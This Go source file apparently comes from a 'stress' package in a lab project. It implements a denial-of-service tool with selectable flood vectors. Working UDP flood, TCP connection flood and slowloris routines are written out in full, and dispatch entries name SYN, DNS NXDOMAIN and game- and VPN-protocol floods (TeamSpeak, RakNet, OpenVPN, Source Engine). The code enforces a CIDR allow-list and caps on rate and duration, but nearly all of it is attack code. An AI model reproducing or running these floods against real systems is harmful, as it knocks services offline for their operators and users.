package stress

import (
	"context"
	"crypto/rand"
	"errors"
	"fmt"
	"net"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"atomic-lab/internal/propagation"
)

// VectorConfig selects one DDoS/load vector. Every vector requires an explicit
// propagation.Scope (allowed CIDRs) and refuses targets outside it.
type VectorConfig struct {
	// Vector is one of: http, udp, tcp, syn, slowloris, slowpost, dnsq,
	// teamspeak, raknet, raknet-handshake, openvpn, vse.
	// raknet-handshake is experimental: it sends a minimal fixed-size
	// RakNet OpenConnectionRequest1 packet (no request2, no MTU padding).
	Vector string
	// Targets are host:port literals (IP addresses only) for every non-http
	// vector.
	Targets []string
	// URLs are http(s) URLs for the http vector.
	URLs []string
	// Scope is the mandatory lab allow-list.
	Scope *propagation.Scope
	// Concurrency is the worker/connection count (1..256).
	Concurrency int
	// Duration caps the run (default 10s, max 5m).
	Duration time.Duration
	// MaxRequests caps total attempts (packets/connections/requests).
	MaxRequests int64
	// Timeout is the per-operation dial/write timeout.
	Timeout time.Duration
	// PayloadSize is the UDP/TCP payload size, the HTTP body size, or the
	// slowpost dribble chunk size (default 1 byte, max 256). Protocol-shaped
	// vectors (teamspeak, raknet, raknet-handshake, openvpn, vse) keep a fixed
	// wire format and accept it only as an optional datagram budget (0 = fixed
	// packet size; values below the packet size or above 1472 are rejected).
	PayloadSize int
	// Method is the HTTP verb for the http vector.
	Method string
	// Randomize varies HTTP headers per request.
	Randomize bool
	// RateLimit caps total attempts per second (0 = unlimited).
	RateLimit int
	// KeepAlive (http vector) requests keep-alive explicitly and drains
	// response bodies so the transport reuses connections. Default off.
	KeepAlive bool
	// NoCache (http vector) sends "Cache-Control: no-cache" and
	// "Pragma: no-cache" on every request. Default off.
	NoCache bool
	// ValidateResponse (protocol UDP vectors) sends one read-only probe to
	// the first target before flooding and requires a matching protocol reply.
	// Supported for vse, raknet, raknet-handshake and openvpn; teamspeak has no
	// confidently documented reply marker and skips validation. Default off.
	ValidateResponse bool
	// ResponseTimeout bounds the validation probe (defaults to Timeout when
	// zero). Only used when ValidateResponse is true.
	ResponseTimeout time.Duration
}

// VectorStats is the outcome of RunVector.
type VectorStats struct {
	Vector     string `json:"vector"`
	Attempts   int64  `json:"attempts"`
	Sent       int64  `json:"sent"`
	Bytes      int64  `json:"bytes"`
	Errors     int64  `json:"errors"`
	DurationMs int64  `json:"duration_ms"`
}

// ErrUnsupportedVector is returned for an unknown vector name.
var ErrUnsupportedVector = errors.New("stress: unsupported vector")

type rateLimiter struct {
	mu       sync.Mutex
	next     time.Time
	interval time.Duration
}

func newRateLimiter(rate int) *rateLimiter {
	if rate <= 0 {
		return nil
	}
	if rate > 1_000_000 {
		rate = 1_000_000
	}
	return &rateLimiter{interval: time.Second / time.Duration(rate)}
}

func (l *rateLimiter) wait(ctx context.Context) bool {
	if l == nil {
		return ctx.Err() == nil
	}
	l.mu.Lock()
	now := time.Now()
	if l.next.Before(now) {
		l.next = now
	}
	t := l.next
	l.next = t.Add(l.interval)
	l.mu.Unlock()
	d := time.Until(t)
	if d <= 0 {
		return ctx.Err() == nil
	}
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-ctx.Done():
		return false
	case <-timer.C:
		return true
	}
}

func reserve(counter *atomic.Int64, max int64) bool {
	for {
		cur := counter.Load()
		if cur >= max {
			return false
		}
		if counter.CompareAndSwap(cur, cur+1) {
			return true
		}
	}
}

func randomPayload(n int) []byte {
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		for i := range buf {
			buf[i] = byte(i*31 + 7)
		}
	}
	return buf
}

// ParseScopedTarget validates "ip:port" against scope and returns the literal.
func ParseScopedTarget(raw string, scope *propagation.Scope, proto string) (string, int, error) {
	if scope == nil {
		return "", 0, ErrScopeRequired
	}
	h, p, err := net.SplitHostPort(strings.TrimSpace(raw))
	if err != nil {
		return "", 0, fmt.Errorf("stress: invalid target %q: %w", raw, err)
	}
	ip := net.ParseIP(h)
	if ip == nil {
		return "", 0, fmt.Errorf("%w: target %q is not an IP literal", ErrOutOfScope, raw)
	}
	port, err := strconv.Atoi(p)
	if err != nil || port < 1 || port > 65535 {
		return "", 0, fmt.Errorf("stress: invalid port in %q", raw)
	}
	if err := scope.Check(propagation.Target{Address: ip.String(), Port: port, Protocol: proto}); err != nil {
		return "", 0, fmt.Errorf("%w: %s", ErrOutOfScope, raw)
	}
	return net.JoinHostPort(ip.String(), strconv.Itoa(port)), port, nil
}

// RunVector dispatches to the requested flood vector.
func RunVector(ctx context.Context, cfg VectorConfig) (VectorStats, error) {
	if cfg.Scope == nil {
		return VectorStats{}, ErrScopeRequired
	}
	vector := strings.ToLower(strings.TrimSpace(cfg.Vector))
	if vector == "" {
		vector = "http"
	}
	conc := cfg.Concurrency
	if conc <= 0 {
		conc = 16
	}
	if conc > 256 {
		return VectorStats{}, errors.New("stress: concurrency exceeds lab cap 256")
	}
	duration := cfg.Duration
	if duration <= 0 {
		duration = 10 * time.Second
	}
	if duration > 5*time.Minute {
		return VectorStats{}, errors.New("stress: duration exceeds lab cap 5m")
	}
	maxReq := cfg.MaxRequests
	if maxReq <= 0 {
		maxReq = 100_000
	}
	if maxReq > 10_000_000 {
		return VectorStats{}, errors.New("stress: max_requests exceeds lab cap 10000000")
	}
	timeout := cfg.Timeout
	if timeout <= 0 {
		timeout = 3 * time.Second
	}
	if cfg.ResponseTimeout <= 0 {
		cfg.ResponseTimeout = timeout
	}
	cfg.Concurrency, cfg.Duration, cfg.MaxRequests, cfg.Timeout = conc, duration, maxReq, timeout

	if vector == "http" {
		urls := cfg.URLs
		if len(urls) == 0 {
			urls = cfg.Targets
		}
		st, err := Run(ctx, Config{
			URLs: urls, Scope: cfg.Scope, Concurrency: conc, Duration: duration,
			MaxRequests: int(maxReq), Timeout: timeout, RateLimit: cfg.RateLimit,
			Method: cfg.Method, BodySize: cfg.PayloadSize, RandomizeHeaders: cfg.Randomize,
			KeepAlive: cfg.KeepAlive, NoCache: cfg.NoCache,
		})
		if err != nil {
			return VectorStats{}, err
		}
		return VectorStats{Vector: "http", Attempts: st.Requests, Sent: st.Requests, Errors: st.Errors, DurationMs: st.DurationMs}, nil
	}

	if len(cfg.Targets) == 0 {
		return VectorStats{}, errors.New("stress: no targets")
	}
	normalized := make([]string, 0, len(cfg.Targets))
	for _, raw := range cfg.Targets {
		t, _, err := ParseScopedTarget(raw, cfg.Scope, vector)
		if err != nil {
			return VectorStats{}, err
		}
		normalized = append(normalized, t)
	}
	cfg.Targets = normalized

	switch vector {
	case "udp":
		return runUDP(ctx, cfg)
	case "tcp":
		return runTCP(ctx, cfg)
	case "slowloris":
		return runSlowloris(ctx, cfg)
	case "slowpost":
		return runSlowPost(ctx, cfg, slowPostDefaultInterval)
	case "syn":
		return runSYN(ctx, cfg)
	case "dnsq", "dns", "nxdomain":
		return runDNSQ(ctx, cfg)
	case "teamspeak":
		return runProtocolUDP(ctx, cfg, "teamspeak", teamspeakStatusQueryLen, buildTeamSpeakStatusQuery)
	case "raknet":
		return runProtocolUDP(ctx, cfg, "raknet", raknetUnconnectedPingLen, buildRakNetUnconnectedPing)
	case "raknet-handshake":
		return runProtocolUDP(ctx, cfg, "raknet-handshake", raknetOpenConnectionRequest1Len, buildRakNetOpenConnectionRequest1)
	case "openvpn":
		return runProtocolUDP(ctx, cfg, "openvpn", openvpnHardResetLen, buildOpenVPNHardReset)
	case "vse":
		return runProtocolUDP(ctx, cfg, "vse", vseA2SInfoQueryLen, buildVSEA2SInfoQuery)
	default:
		return VectorStats{}, fmt.Errorf("%w: %s", ErrUnsupportedVector, vector)
	}
}

func runUDP(ctx context.Context, cfg VectorConfig) (VectorStats, error) {
	size := cfg.PayloadSize
	if size <= 0 {
		size = 512
	}
	if size > 65507 {
		return VectorStats{}, errors.New("stress: udp payload exceeds 65507 bytes")
	}
	targets := make([]*net.UDPAddr, 0, len(cfg.Targets))
	for _, t := range cfg.Targets {
		a, err := net.ResolveUDPAddr("udp", t)
		if err != nil {
			return VectorStats{}, err
		}
		targets = append(targets, a)
	}
	payload := randomPayload(size)
	limiter := newRateLimiter(cfg.RateLimit)
	runCtx, cancel := context.WithTimeout(ctx, cfg.Duration)
	defer cancel()
	start := time.Now()
	var attempts, sent, bytesSent, errCount atomic.Int64
	var next atomic.Uint64
	var wg sync.WaitGroup
	for w := 0; w < cfg.Concurrency; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			var conn *net.UDPConn
			var cur string
			defer func() {
				if conn != nil {
					_ = conn.Close()
				}
			}()
			for {
				if runCtx.Err() != nil {
					return
				}
				if !limiter.wait(runCtx) {
					return
				}
				if !reserve(&attempts, cfg.MaxRequests) {
					return
				}
				tgt := targets[int(next.Add(1)-1)%len(targets)]
				if conn == nil || cur != tgt.String() {
					if conn != nil {
						_ = conn.Close()
						conn = nil
					}
					c, err := net.DialUDP("udp", nil, tgt)
					if err != nil {
						errCount.Add(1)
						continue
					}
					conn, cur = c, tgt.String()
				}
				_ = conn.SetWriteDeadline(time.Now().Add(cfg.Timeout))
				n, err := conn.Write(payload)
				if err != nil {
					errCount.Add(1)
					_ = conn.Close()
					conn = nil
					continue
				}
				sent.Add(1)
				bytesSent.Add(int64(n))
			}
		}()
	}
	wg.Wait()
	return VectorStats{Vector: "udp", Attempts: attempts.Load(), Sent: sent.Load(), Bytes: bytesSent.Load(), Errors: errCount.Load(), DurationMs: time.Since(start).Milliseconds()}, nil
}

func runTCP(ctx context.Context, cfg VectorConfig) (VectorStats, error) {
	size := cfg.PayloadSize
	if size < 0 || size > 1<<20 {
		return VectorStats{}, errors.New("stress: tcp payload size outside 0..1048576")
	}
	targets := make([]string, 0, len(cfg.Targets))
	for _, t := range cfg.Targets {
		a, err := net.ResolveTCPAddr("tcp", t)
		if err != nil {
			return VectorStats{}, err
		}
		targets = append(targets, a.String())
	}
	payload := randomPayload(size)
	limiter := newRateLimiter(cfg.RateLimit)
	runCtx, cancel := context.WithTimeout(ctx, cfg.Duration)
	defer cancel()
	start := time.Now()
	var attempts, sent, bytesSent, errCount atomic.Int64
	var next atomic.Uint64
	var wg sync.WaitGroup
	dialer := net.Dialer{Timeout: cfg.Timeout}
	for w := 0; w < cfg.Concurrency; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				if runCtx.Err() != nil {
					return
				}
				if !limiter.wait(runCtx) {
					return
				}
				if !reserve(&attempts, cfg.MaxRequests) {
					return
				}
				tgt := targets[int(next.Add(1)-1)%len(targets)]
				conn, err := dialer.DialContext(runCtx, "tcp", tgt)
				if err != nil {
					errCount.Add(1)
					continue
				}
				sent.Add(1)
				if len(payload) > 0 {
					_ = conn.SetWriteDeadline(time.Now().Add(cfg.Timeout))
					if n, err := conn.Write(payload); err != nil {
						errCount.Add(1)
					} else {
						bytesSent.Add(int64(n))
					}
				}
				_ = conn.Close()
			}
		}()
	}
	wg.Wait()
	return VectorStats{Vector: "tcp", Attempts: attempts.Load(), Sent: sent.Load(), Bytes: bytesSent.Load(), Errors: errCount.Load(), DurationMs: time.Since(start).Milliseconds()}, nil
}

func runSlowloris(ctx context.Context, cfg VectorConfig) (VectorStats, error) {
	targets := make([]string, 0, len(cfg.Targets))
	hosts := make([]string, 0, len(cfg.Targets))
	for _, t := range cfg.Targets {
		a, err := net.ResolveTCPAddr("tcp", t)
		if err != nil {
			return VectorStats{}, err
		}
		targets = append(targets, a.String())
		hosts = append(hosts, a.IP.String())
	}
	limiter := newRateLimiter(cfg.RateLimit)
	runCtx, cancel := context.WithTimeout(ctx, cfg.Duration)
	defer cancel()
	start := time.Now()
	var attempts, sent, bytesSent, errCount atomic.Int64
	var next atomic.Uint64
	var wg sync.WaitGroup
	dialer := net.Dialer{Timeout: cfg.Timeout}
	for w := 0; w < cfg.Concurrency; w++ {
		wg.Add(1)
		go func(w int) {
			defer wg.Done()
			for {
				if runCtx.Err() != nil {
					return
				}
				if !limiter.wait(runCtx) {
					return
				}
				if !reserve(&attempts, cfg.MaxRequests) {
					return
				}
				idx := int(next.Add(1)-1) % len(targets)
				conn, err := dialer.DialContext(runCtx, "tcp", targets[idx])
				if err != nil {
					errCount.Add(1)
					continue
				}
				sent.Add(1)
				// Announce a request but never finish the header block: the
				// server keeps the connection (and a request slot) open.
				head := fmt.Sprintf("GET /%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\nAccept: */*\r\nAccept-Language: en-US,en;q=0.9\r\nConnection: keep-alive\r\nX-Request-Id: %d\r\n", attempts.Load(), hosts[idx], next.Load())
				_ = conn.SetWriteDeadline(time.Now().Add(cfg.Timeout))
				if n, err := conn.Write([]byte(head)); err != nil {
					errCount.Add(1)
					_ = conn.Close()
					continue
				} else {
					bytesSent.Add(int64(n))
				}
				ticker := time.NewTicker(3 * time.Second)
				keep := true
				for keep {
					select {
					case <-runCtx.Done():
						keep = false
					case <-ticker.C:
						_ = conn.SetWriteDeadline(time.Now().Add(cfg.Timeout))
						if n, err := conn.Write([]byte(fmt.Sprintf("X-Pad-%d: keep-alive\r\n", next.Add(1)))); err != nil {
							errCount.Add(1)
							keep = false
						} else {
							bytesSent.Add(int64(n))
						}
					}
				}
				ticker.Stop()
				_ = conn.Close()
			}
		}(w)
	}
	wg.Wait()
	return VectorStats{Vector: "slowloris", Attempts: attempts.Load(), Sent: sent.Load(), Bytes: bytesSent.Load(), Errors: errCount.Load(), DurationMs: time.Since(start).Milliseconds()}, nil
}
